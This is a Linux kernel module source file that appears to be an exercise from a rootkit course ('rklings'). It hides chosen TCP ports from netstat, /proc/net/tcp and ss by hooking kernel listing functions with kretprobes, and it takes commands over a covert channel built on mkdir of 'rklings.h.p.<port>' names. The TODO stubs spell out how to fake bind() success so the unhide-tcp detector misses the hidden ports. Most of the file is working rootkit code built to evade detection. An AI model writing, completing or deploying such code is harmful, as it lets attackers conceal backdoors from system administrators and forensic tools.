// SPDX-License-Identifier: GPL-2.0
#include <linux/in.h>
#include <linux/init.h>
#include <linux/kprobes.h>
#include <linux/module.h>
#include <linux/printk.h>
#include <linux/ptrace.h>
#include <linux/seq_file.h>
#include <linux/skbuff.h>
#include <linux/socket.h>
#include <linux/spinlock.h>
#include <linux/string.h>
#include <linux/uaccess.h>
#include <net/inet_sock.h>

#define RK_PREFIX	"rklings."
#define RK_PREFIX_LEN	8
#define RK_PATH_MAX	128
#define RK_TARGET_MAX	32
#define RK_NAME_MAX	64

struct rk_target_list {
	spinlock_t lock;
	char targets[RK_TARGET_MAX][RK_NAME_MAX];
	int count;
};

static struct rk_target_list port_targets;

static int rk_target_add(struct rk_target_list *list, const char *name)
{
	unsigned long flags;
	int ret = 0;

	spin_lock_irqsave(&list->lock, flags);
	if (list->count >= RK_TARGET_MAX) {
		ret = -ENOSPC;
		goto out;
	}
	strscpy(list->targets[list->count], name, RK_NAME_MAX);
	list->count++;
out:
	spin_unlock_irqrestore(&list->lock, flags);
	return ret;
}

static int rk_target_remove(struct rk_target_list *list, const char *name)
{
	unsigned long flags;
	int i, ret = -ENOENT;

	spin_lock_irqsave(&list->lock, flags);
	for (i = 0; i < list->count; i++) {
		if (strcmp(list->targets[i], name) != 0)
			continue;
		if (i < list->count - 1)
			memmove(&list->targets[i], &list->targets[i + 1],
				(list->count - i - 1) * RK_NAME_MAX);
		list->count--;
		ret = 0;
		break;
	}
	spin_unlock_irqrestore(&list->lock, flags);
	return ret;
}

static bool rk_target_match(struct rk_target_list *list, const char *name)
{
	unsigned long flags;
	bool found = false;
	int i;

	spin_lock_irqsave(&list->lock, flags);
	for (i = 0; i < list->count; i++) {
		if (strcmp(list->targets[i], name) == 0) {
			found = true;
			break;
		}
	}
	spin_unlock_irqrestore(&list->lock, flags);
	return found;
}

/* Match a TCP port against the target list by its decimal text, the same form
 * mkdir rklings.h.p.<port> stored.  Port 0 is the wildcard "pick a port" and
 * can never be a hidden target, so it is rejected without taking the lock.
 */
static bool __maybe_unused rk_port_is_target(unsigned short port)
{
	char name[RK_NAME_MAX];

	if (port == 0)
		return false;
	snprintf(name, sizeof(name), "%u", port);
	return rk_target_match(&port_targets, name);
}

/* ---- tcp seq_show interception (supplied, from L13) ----
 * tcp4_seq_show and tcp6_seq_show print one row of /proc/net/tcp.  The entry
 * handler records how long the seq_file buffer was before the row was written;
 * the return handler rewinds it to that length for a hidden port, so the row
 * never reaches the reader.  This is the listing filter netstat and
 * cat /proc/net/tcp go through.
 */

struct tcp_show_data {
	struct seq_file *seq;
	int saved_count;
	struct sock *sk;
};

static int tcp_show_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct tcp_show_data *data;

	data = (struct tcp_show_data *)ri->data;
	data->seq = (struct seq_file *)regs->di;
	data->saved_count = data->seq->count;
	data->sk = (struct sock *)regs->si;
	return 0;
}

static int tcp_show_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct tcp_show_data *data;
	struct inet_sock *inet;
	unsigned short sport;
	char port_str[8];

	data = (struct tcp_show_data *)ri->data;

	if (data->sk == SEQ_START_TOKEN)
		return 0;

	inet = inet_sk(data->sk);
	sport = ntohs(inet->inet_sport);
	snprintf(port_str, sizeof(port_str), "%u", sport);

	if (rk_target_match(&port_targets, port_str))
		data->seq->count = data->saved_count;

	return 0;
}

static struct kretprobe tcp4_probe = {
    .handler = tcp_show_return,
    .entry_handler = tcp_show_entry,
    .data_size = sizeof(struct tcp_show_data),
    .maxactive = 20,
    .kp.symbol_name = "tcp4_seq_show",
};

static struct kretprobe tcp6_probe = {
    .handler = tcp_show_return,
    .entry_handler = tcp_show_entry,
    .data_size = sizeof(struct tcp_show_data),
    .maxactive = 20,
    .kp.symbol_name = "tcp6_seq_show",
};

/* ---- inet_diag interception (supplied, from L14) ----
 * ss does not read /proc/net/tcp.  It asks the kernel over the sock_diag
 * netlink socket, and inet_sk_diag_fill writes one socket's answer into a reply
 * skb.  The entry handler records the reply length before the row is added; the
 * return handler trims the skb back to that length for a hidden port, so ss
 * never sees it.  This is the listing filter ss goes through.
 */

struct inet_diag_data {
	struct sk_buff *skb;
	unsigned int saved_len;
	bool hide;
};

static int inet_diag_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct inet_diag_data *data = (struct inet_diag_data *)ri->data;
	struct inet_sock *inet = inet_sk((struct sock *)regs->di);
	char port_str[8];

	data->skb = (struct sk_buff *)regs->dx;
	data->saved_len = data->skb->len;
	snprintf(port_str, sizeof(port_str), "%u", ntohs(inet->inet_sport));
	data->hide = rk_target_match(&port_targets, port_str);
	return 0;
}

static int inet_diag_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct inet_diag_data *data = (struct inet_diag_data *)ri->data;

	if (data->hide && regs_return_value(regs) == 0 &&
	    data->skb->len > data->saved_len)
		skb_trim(data->skb, data->saved_len);
	return 0;
}

static struct kretprobe rk_inet_diag_probe = {
    .handler = inet_diag_return,
    .entry_handler = inet_diag_entry,
    .data_size = sizeof(struct inet_diag_data),
    .maxactive = 64,
    .kp.symbol_name = "inet_sk_diag_fill",
};

/* ---- inet_bind interception (the exercise capability) ----
 * Hiding a held port from ss and netstat is what makes it suspicious to
 * unhide-tcp.  unhide-tcp bind-probes every port: it opens a fresh socket and
 * calls bind().  A port that a real listener holds answers that bind with
 * -EADDRINUSE, and unhide-tcp cross-checks that against ss.  A port that is in
 * use but not in ss is the exact contradiction it reports as a hidden port.
 *
 * inet_bind is the AF_INET bind handler the bind() syscall reaches:
 *
 *     int inet_bind(struct socket *sock, struct sockaddr *uaddr, int addr_len);
 *
 * To close the contradiction, make the probing bind observe success for a
 * hidden port.  The entry handler reads the requested port out of the address
 * argument and arms the lie only when that port is one of ours.  The return
 * handler overwrites -EADDRINUSE with 0, so unhide-tcp sees the port as free
 * and never cross-checks it against ss.
 *
 * Nothing in the kernel's port table changes: the socket never claimed the
 * port, so the real listener keeps it and keeps accepting clients.  The hook
 * only rewrites the value the probing caller reads back.  bind() is called
 * system-wide, so every non-target bind returns its real result untouched.
 */

struct rk_bind_data {
	bool hide;
};

static int rk_bind_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct rk_bind_data *data = (struct rk_bind_data *)ri->data;
	struct sockaddr_in *addr;

	data->hide = false;

	// TODO 1: decide whether this bind must observe a fake success.
	//
	// 1. Read the second argument, the bind address, with
	//    regs_get_kernel_argument(regs, 1), and cast it to struct sockaddr_in.
	//    If it is NULL or its sin_family is not AF_INET, return 0: this bind is
	//    not an IPv4 bind we care about, and there is nothing captured to
	//    release.
	// 2. Turn addr->sin_port into host byte order with ntohs().  If
	//    rk_port_is_target() of that port is true, set data->hide = true so the
	//    return handler rewrites -EADDRINUSE into success.
	//
	// This handler takes no lock and allocates nothing, so every early return
	// releases nothing.
	(void)addr;

	return 0;
}

static int rk_bind_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct rk_bind_data *data = (struct rk_bind_data *)ri->data;

	// TODO 2: turn a probing bind on a hidden port into a success.
	//
	// When data->hide is set, call regs_set_return_value(regs, 0) so inet_bind
	// returns 0 and the probing caller reads the port as free.  When it is not
	// set, leave the real return value in place.  There is nothing to free on
	// either path.
	(void)data;

	return 0;
}

static struct kretprobe rk_bind_probe = {
    .handler = rk_bind_return,
    .entry_handler = rk_bind_entry,
    .data_size = sizeof(struct rk_bind_data),
    .maxactive = 20,
    .kp.symbol_name = "inet_bind",
};

/* ---- mkdir command dispatcher (supplied, from L13) ---- */

typedef int (*rk_handler_t)(const char *arg);

struct rk_cmd_entry {
	const char *key;
	rk_handler_t handler;
};

static int cmd_hide_port(const char *arg)   { return rk_target_add(&port_targets, arg); }
static int cmd_unhide_port(const char *arg) { return rk_target_remove(&port_targets, arg); }

static const struct rk_cmd_entry cmd_table[] = {
	{ "h.p", cmd_hide_port },
	{ "u.p", cmd_unhide_port },
};

static int rk_dispatch(const char *name)
{
	const struct rk_cmd_entry *best = NULL;
	int best_len = 0;
	const char *arg;
	int i;

	for (i = 0; i < ARRAY_SIZE(cmd_table); i++) {
		int klen = strlen(cmd_table[i].key);

		if (strncmp(name, cmd_table[i].key, klen) != 0)
			continue;
		if (name[klen] != '\0' && name[klen] != '.')
			continue;
		if (klen > best_len) {
			best = &cmd_table[i];
			best_len = klen;
		}
	}

	if (!best)
		return -ENOENT;

	arg = name[best_len] == '.' ? name + best_len + 1 : NULL;
	return best->handler(arg);
}

struct rk_mkdir_data {
	int result;
	bool intercepted;
};

static int rk_mkdir_do_entry(struct kretprobe_instance *inst,
			     const char __user *pathname)
{
	struct rk_mkdir_data *data;
	char buf[RK_PATH_MAX];
	long copied;

	data = (struct rk_mkdir_data *)inst->data;
	data->intercepted = false;

	copied = strncpy_from_user(buf, pathname, sizeof(buf));
	if (copied <= 0)
		return 0;

	if (strncmp(buf, RK_PREFIX, RK_PREFIX_LEN) != 0)
		return 0;

	data->result = rk_dispatch(buf + RK_PREFIX_LEN);
	data->intercepted = true;

	put_user('\0', (char __user *)pathname);
	return 0;
}

static int rk_mkdir_entry_mkdir(struct kretprobe_instance *inst,
				struct pt_regs *regs)
{
	struct pt_regs *uregs;

	uregs = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	if (!uregs)
		return 0;
	return rk_mkdir_do_entry(inst, (const char __user *)uregs->di);
}

static int rk_mkdir_entry_mkdirat(struct kretprobe_instance *inst,
				  struct pt_regs *regs)
{
	struct pt_regs *uregs;

	uregs = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	if (!uregs)
		return 0;
	return rk_mkdir_do_entry(inst, (const char __user *)uregs->si);
}

static int rk_mkdir_return(struct kretprobe_instance *inst,
			   struct pt_regs *regs)
{
	struct rk_mkdir_data *data;

	data = (struct rk_mkdir_data *)inst->data;
	if (data->intercepted)
		regs_set_return_value(regs, (unsigned long)(long)data->result);
	return 0;
}

static struct kretprobe rk_mkdir_probe = {
    .kp.symbol_name = "__x64_sys_mkdir",
    .entry_handler = rk_mkdir_entry_mkdir,
    .handler = rk_mkdir_return,
    .data_size = sizeof(struct rk_mkdir_data),
    .maxactive = 8,
};

static struct kretprobe rk_mkdirat_probe = {
    .kp.symbol_name = "__x64_sys_mkdirat",
    .entry_handler = rk_mkdir_entry_mkdirat,
    .handler = rk_mkdir_return,
    .data_size = sizeof(struct rk_mkdir_data),
    .maxactive = 8,
};

/* ---- module lifecycle ----
 * The new bind probe registers last and unregisters first, so teardown runs in
 * the exact reverse of registration and every partial-init failure unwinds only
 * the probes already installed.
 */

static int __init rk_init(void)
{
	int ret;

	spin_lock_init(&port_targets.lock);

	ret = register_kretprobe(&tcp4_probe);
	if (ret)
		return ret;

	ret = register_kretprobe(&tcp6_probe);
	if (ret)
		goto fail_tcp6;

	ret = register_kretprobe(&rk_inet_diag_probe);
	if (ret)
		goto fail_diag;

	ret = register_kretprobe(&rk_mkdir_probe);
	if (ret)
		goto fail_mkdir;

	ret = register_kretprobe(&rk_mkdirat_probe);
	if (ret)
		goto fail_mkdirat;

	ret = register_kretprobe(&rk_bind_probe);
	if (ret)
		goto fail_bind;

	pr_info("rklings: loaded\n");
	return 0;

fail_bind:
	unregister_kretprobe(&rk_mkdirat_probe);
fail_mkdirat:
	unregister_kretprobe(&rk_mkdir_probe);
fail_mkdir:
	unregister_kretprobe(&rk_inet_diag_probe);
fail_diag:
	unregister_kretprobe(&tcp6_probe);
fail_tcp6:
	unregister_kretprobe(&tcp4_probe);
	return ret;
}

static void __exit rk_exit(void)
{
	pr_info("rklings: unloaded\n");
	unregister_kretprobe(&rk_bind_probe);
	unregister_kretprobe(&rk_mkdirat_probe);
	unregister_kretprobe(&rk_mkdir_probe);
	unregister_kretprobe(&rk_inet_diag_probe);
	unregister_kretprobe(&tcp6_probe);
	unregister_kretprobe(&tcp4_probe);
}

module_init(rk_init);
module_exit(rk_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Hold a hidden TCP port against the unhide-tcp bind probe");
